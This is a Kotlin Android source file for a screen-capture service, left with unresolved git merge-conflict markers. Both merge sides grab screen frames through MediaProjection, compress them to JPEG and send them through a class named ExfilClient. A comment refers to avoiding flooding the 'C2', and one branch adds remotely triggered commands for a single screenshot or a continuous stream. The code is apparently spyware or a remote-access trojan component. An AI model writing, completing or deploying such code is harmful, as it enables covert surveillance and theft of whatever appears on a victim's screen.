package com.ujicoba

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.DisplayMetrics
import android.view.WindowManager
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicBoolean

class ScreenCaptureService : Service() {
<<<<<<< HEAD
=======
    companion object {
        const val ACTION_SCREENSHOT_ONCE = "com.ujicoba.ACTION_SCREENSHOT_ONCE"
        const val ACTION_START_STREAM = "com.ujicoba.ACTION_START_STREAM"
        const val ACTION_STOP_STREAM = "com.ujicoba.ACTION_STOP_STREAM"
        @Volatile var isRunning = false
        @Volatile var streamMode = false
    }

>>>>>>> 0f58d4c (fix 8)
    private var projection: MediaProjection? = null
    private var imageReader: ImageReader? = null
    private var virtualDisplay: android.hardware.display.VirtualDisplay? = null
    private val handler = Handler(Looper.getMainLooper())
    private val stopped = AtomicBoolean(false)
<<<<<<< HEAD
    private var lastFrameTime = 0L
    private val minFrameInterval = 1000L // 1 FPS untuk menghindari OOM & banjir C2
=======
    private var width = 0
    private var height = 0
    private var dpi = 0
>>>>>>> 0f58d4c (fix 8)

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(1, buildNotification())

<<<<<<< HEAD
        val resultCode = intent?.getIntExtra("code", 0) ?: 0
        val data: Intent? = intent?.getParcelableExtra("data")
        if (data == null) {
            stopSelf()
            return START_NOT_STICKY
        }

=======
        val action = intent?.action
        if (action == ACTION_STOP_STREAM) {
            streamMode = false
            return START_STICKY
        }
        if (action == ACTION_START_STREAM) {
            streamMode = true
            if (projection == null) initProjection(intent)
            return START_STICKY
        }
        if (action == ACTION_SCREENSHOT_ONCE) {
            captureOnce()
            return START_STICKY
        }

        if (projection == null) initProjection(intent)
        isRunning = true
        return START_STICKY
    }

    private fun initProjection(intent: Intent?) {
        val resultCode = intent?.getIntExtra("code", 0) ?: 0
        val data: Intent? = intent?.getParcelableExtra("data")
        if (data == null) {
            stopSelf(); return
        }
>>>>>>> 0f58d4c (fix 8)
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        try {
            projection = mpm.getMediaProjection(resultCode, data)
        } catch (e: Exception) {
<<<<<<< HEAD
            stopSelf()
            return START_NOT_STICKY
        }

        projection?.registerCallback(object : MediaProjection.Callback() {
            override fun onStop() {
                stopped.set(true)
                stopSelf()
            }
        }, handler)

        startCapture()
        return START_STICKY
    }

    private fun buildNotification(): Notification {
        val channelId = "ujicoba_capture"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            val ch = NotificationChannel(
                channelId, "UjiCoba Capture", NotificationManager.IMPORTANCE_LOW
            )
            nm.createNotificationChannel(ch)
        }
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, channelId)
                .setContentTitle("UjiCoba")
                .setContentText("Capture aktif")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setContentTitle("UjiCoba")
                .setContentText("Capture aktif")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build()
        }
    }

    private fun startCapture() {
=======
            stopSelf(); return
        }
        projection?.registerCallback(object : MediaProjection.Callback() {
            override fun onStop() {
                stopped.set(true); stopSelf()
            }
        }, handler)

>>>>>>> 0f58d4c (fix 8)
        val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val metrics = DisplayMetrics()
        @Suppress("DEPRECATION")
        wm.defaultDisplay.getRealMetrics(metrics)
<<<<<<< HEAD
        val w = metrics.widthPixels
        val h = metrics.heightPixels
        val dpi = metrics.densityDpi

        imageReader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2)

        virtualDisplay = projection?.createVirtualDisplay(
            "cap", w, h, dpi,
=======
        width = metrics.widthPixels
        height = metrics.heightPixels
        dpi = metrics.densityDpi

        imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
        virtualDisplay = projection?.createVirtualDisplay(
            "cap", width, height, dpi,
>>>>>>> 0f58d4c (fix 8)
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader!!.surface, null, handler
        )

        imageReader!!.setOnImageAvailableListener({ reader ->
<<<<<<< HEAD
            if (stopped.get()) return@setOnImageAvailableListener
            val now = System.currentTimeMillis()
            if (now - lastFrameTime < minFrameInterval) {
                // skip frame untuk throttle
                try { reader.acquireLatestImage()?.close() } catch (_: Exception) {}
                return@setOnImageAvailableListener
            }
            lastFrameTime = now
            val image = try { reader.acquireLatestImage() } catch (e: Exception) { null } ?: return@setOnImageAvailableListener
            try {
                val plane = image.planes[0]
                val buffer = plane.buffer
                val pixelStride = plane.pixelStride
                val rowStride = plane.rowStride
                val rowPadding = rowStride - pixelStride * w

                val bitmap = Bitmap.createBitmap(
                    w + rowPadding / pixelStride,
                    h,
                    Bitmap.Config.ARGB_8888
                )
                bitmap.copyPixelsFromBuffer(buffer)

                val cropped = Bitmap.createBitmap(bitmap, 0, 0, w, h)
                val baos = ByteArrayOutputStream()
                cropped.compress(Bitmap.CompressFormat.JPEG, 40, baos)
                ExfilClient.sendFrame(baos.toByteArray())

                bitmap.recycle()
                cropped.recycle()
            } catch (e: Exception) {
                // abaikan frame rusak
=======
            if (stopped.get() || !streamMode) {
                try { reader.acquireLatestImage()?.close() } catch (_: Exception) {}
                return@setOnImageAvailableListener
            }
            val image = try { reader.acquireLatestImage() } catch (e: Exception) { null } ?: return@setOnImageAvailableListener
            try {
                sendImage(image)
            } catch (e: Exception) {
>>>>>>> 0f58d4c (fix 8)
            } finally {
                image.close()
            }
        }, handler)
    }

<<<<<<< HEAD
    override fun onDestroy() {
        stopped.set(true)
=======
    private fun sendImage(image: android.media.Image) {
        val plane = image.planes[0]
        val buffer = plane.buffer
        val pixelStride = plane.pixelStride
        val rowStride = plane.rowStride
        val rowPadding = rowStride - pixelStride * width

        val bitmap = Bitmap.createBitmap(width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888)
        bitmap.copyPixelsFromBuffer(buffer)
        val cropped = Bitmap.createBitmap(bitmap, 0, 0, width, height)
        val baos = ByteArrayOutputStream()
        cropped.compress(Bitmap.CompressFormat.JPEG, 40, baos)
        ExfilClient.sendFrame(baos.toByteArray())
        bitmap.recycle(); cropped.recycle()
    }

    private fun captureOnce() {
        if (projection == null) return
        try {
            val image = imageReader?.acquireLatestImage() ?: return
            try {
                sendImage(image)
            } finally {
                image.close()
            }
        } catch (e: Exception) {
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "ujicoba_capture"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            val ch = NotificationChannel(channelId, "UjiCoba Capture", NotificationManager.IMPORTANCE_LOW)
            nm.createNotificationChannel(ch)
        }
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, channelId)
                .setContentTitle("UjiCoba")
                .setContentText("Capture siap")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setContentTitle("UjiCoba")
                .setContentText("Capture siap")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build()
        }
    }

    override fun onDestroy() {
        stopped.set(true)
        isRunning = false
        streamMode = false
>>>>>>> 0f58d4c (fix 8)
        handler.removeCallbacksAndMessages(null)
        try { virtualDisplay?.release() } catch (_: Exception) {}
        try { imageReader?.close() } catch (_: Exception) {}
        try { projection?.stop() } catch (_: Exception) {}
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
